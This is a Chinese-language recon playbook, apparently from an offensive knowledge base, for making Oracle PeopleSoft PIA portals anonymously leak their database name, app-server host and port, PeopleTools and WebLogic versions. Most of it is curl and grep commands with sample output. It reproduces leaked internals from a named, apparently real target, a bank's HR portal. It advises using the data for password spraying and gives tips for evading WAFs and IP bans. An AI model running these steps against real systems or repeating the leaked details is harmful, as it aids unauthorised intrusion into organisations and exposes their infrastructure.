# PeopleSoft PIA 匿名环境信息泄露（DB / AppServ / ToolsRel / localNodes / WebLogic 版本）

## 前置
- 目标为 Oracle PeopleSoft PIA 门户，登录 URL 形如 `/psc/<site>/?cmd=login`
- 响应 `Set-Cookie` 名形如 `<ENV>-443-PORTAL-PSJSESSIONID`（`<ENV>` = PS 环境名，如 PRDONB）
- 零账号 / 零 Cookie / 零 token；仅需 HTTPS 可达
- 本机挂代理或 fake-ip 时必须 `curl --noproxy '*'`（Python: `requests(trust_env=False)`），否则代理错误页会造出假 200 / 假正文
- 全程只读 GET，不对生产做口令尝试

## 0) 确定 site 名
从门户入口或 302 Location 取 `<site>`（常见 `hr`、`employee`、`hrms`、`psp`）。
</site> 错会 404 或被 SPA 兜底页吞掉。

## 1) 根路径：中间件版本
```bash
HOST=pessoas.example.com
curl -sk --noproxy '*' -D - "https://$HOST/" -o root.html
grep -oiE 'Welcome to Weblogic Application Server [0-9.]+' root.html
```
命中样例：
```
Welcome to Weblogic Application Server 14.1.1.0.0
```
说明 PIA 直接部署在 WebLogic 上，且未关闭默认欢迎页 → 中间件精确版本可用于 Nday 匹配。

## 2) 取匿名 PIA 会话（访客态）
```bash
curl -sk --noproxy '*' -c cj.txt -D - \
  "https://$HOST/psc/hr/?cmd=login&languageCd=ENG&" -o login.html
grep -E 'PSJSESSIONID|lcsrftoken' cj.txt
```
命中样例：
```
PRDONB-443-PORTAL-PSJSESSIONID   <32hex>
lcsrftoken                      <...>
```
说明 PIA 对未认证访问者也签发门户会话，后续可加载 PIA 页面框架。

## 3) 核心：打 .GBL 页面，读 HTML 注释
```bash
curl -sk --noproxy '*' -b cj.txt -c cj.txt -D - \
  "https://$HOST/psc/hr/EMPLOYEE/HRMS/c/NUI_FRAMEWORK.PT_LANDINGPAGE.GBL" \
  -o landing.html

grep -oE 'User=[^;]*; *DB=[^;]*; *AppServ=[^;]*' landing.html
grep -oE 'ToolsRel=[0-9.]+' landing.html
grep -oE "localNodes *= *\[[^]]*\]" landing.html
```
命中样例（task#28 / pessoas.itau.com.br，2026-11-14）：
```
User=sso_default_user; DB=HRITPRD/ORACLE; AppServ=//scxxp1286cla:11000; ToolsRel=8.59.04
localNodes = ['HRITPRD','HRMS']
```
含义：
- `User=sso_default_user` —— 当前是默认访客账号（未认证）
- `DB=HRITPRD/ORACLE` —— 生产数据库名与 DBMS 类型（可直接用于 DBA 口令喷洒/数据库侧攻击的目标命名）
- `AppServ=//scxxp1286cla:11000` —— 应用服务器主机名 + JSLT(Tuxedo) 端口，内网定位用
- `ToolsRel=8.59.04` —— PeopleTools 精确版本，用于选择对应 CPU/漏洞
- `localNodes=[...]` —— PeopleSoft 节点名（PIA 首页 JS 里）

## 4) 可选：自定义组件复现同一注释
从登录页/首页链接里抄一个真实组件路径（如 onboarding 组件），重复步骤 3，确认注释来自框架而非某个组件：
```
/psc/<site>/EMPLOYEE/HRMS/c/<PRODUCT>.<COMPONENT>.GBL
```
样例：`/psc/hr/EMPLOYEE/HRMS/c/ITAU_ONBOARDING.ITAU_ONB_RNV_SENHA.GBL` → 200/20887B，同一份注释。

## 5) 对照实验（排除"组件特性"误判）
请求一个随机不存在的组件：
```bash
curl -sk --noproxy '*' -b cj.txt -D - \
  "https://$HOST/psc/hr/EMPLOYEE/HRMS/c/ZZQX7K2_NOTEXIST.GBL" -o neg.html
```
实测：200/17369B，正文「Você não está autorizado a acessar esta página.」——与真实组件的拒绝页一致，说明鉴权正常、泄露点只在页面框架层。

## 判据（三条同时满足才算命中）
1. `.GBL` 响应 200 且页面 HTML 注释出现 `DB=<库名>/ORACLE`
2. 同一注释出现 `AppServ=//<主机名>:<端口>`
3. 出现 `ToolsRel=<8.xx.xx>`

只有 `<ENV>-443-PORTAL-PSJSESSIONID` 环境名 = 低价值指纹，不算本条成果。

## 失败时的常见原因
- **无 DB/AppServ 注释**：该环境在 web profile 里开了隐藏环境信息（生产硬化），本条不成立
- **拿不到 PSJSESSIONID**：`<site>` 名错，或门户被边缘 WAF 拦（403 / 连接重置）；换出口或直连源站
- **返回 CDN 缓存页**：加随机 query、带 Cookie 再请求
- **200 但正文是登录页**：会话未建立，检查 Cookie jar 是否写盘（`-c`/`-b` 同一文件）
- **IP 级封禁**：降低频率（≥2s/请求），不要连续枚举组件

## 影响与边界
- 泄露内容：内部数据库名、应用服务器主机名/端口、PeopleTools 与 WebLogic 版本、PS 节点名
- 不产出员工/候选人业务数据；价值在于内网拓扑定位与版本匹配，属 recon 级 info-leak
- 同门户的 PSIGW 匿名面 / 登录 reCAPTCHA 前端校验见 kb 条目
  `peoplesoft-psigw-listeningconnector-unauth-ib-recaptcha-clie`